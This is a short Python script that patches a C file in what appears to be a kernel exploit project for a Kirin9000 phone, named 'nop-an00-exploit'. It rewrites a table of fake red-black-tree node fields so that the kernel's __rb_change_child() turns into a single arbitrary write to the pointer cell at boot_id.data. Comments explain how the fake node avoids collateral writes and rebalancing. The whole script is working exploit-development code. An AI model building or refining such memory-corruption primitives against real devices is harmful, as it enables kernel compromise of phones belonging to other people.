p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\slide.c'
s = open(p, encoding='utf-8').read()

old = """    {WAITER_TREE_ENTRY_OFF, SLIDE_LEAK_SLOT_ALIAS, "tree_pc"},
    {WAITER_TREE_ENTRY_OFF + 0x08, SLIDE_RANDOM_BOOT_ID_DATA, "tree_right"},
    {WAITER_TREE_ENTRY_OFF + 0x10, 0, "tree_left"},"""
new = """    /* Single-write arrangement (no collateral write, no rb_next deref):
     *   child = rb_right = 0      -> "node has only a left child" path
     *   tmp   = rb_left  = value to write (alias of the pointer cell)
     *   parent = pc & ~3 = &boot_id.data - 8
     * __rb_change_child(): parent->rb_left (at .data - 0x10) != node, so it
     * stores tmp into parent->rb_right, which is exactly &boot_id.data.
     * rb_next() then only walks back to that parent, and rebalance is NULL. */
    {WAITER_TREE_ENTRY_OFF,
     ((SLIDE_RANDOM_BOOT_ID_DATA - 0x08) | 1ULL), "tree_pc"},
    {WAITER_TREE_ENTRY_OFF + 0x08, 0, "tree_right"},
    {WAITER_TREE_ENTRY_OFF + 0x10, SLIDE_LEAK_SLOT_ALIAS, "tree_left"},"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('payload: single-write via parent->rb_right at .data')
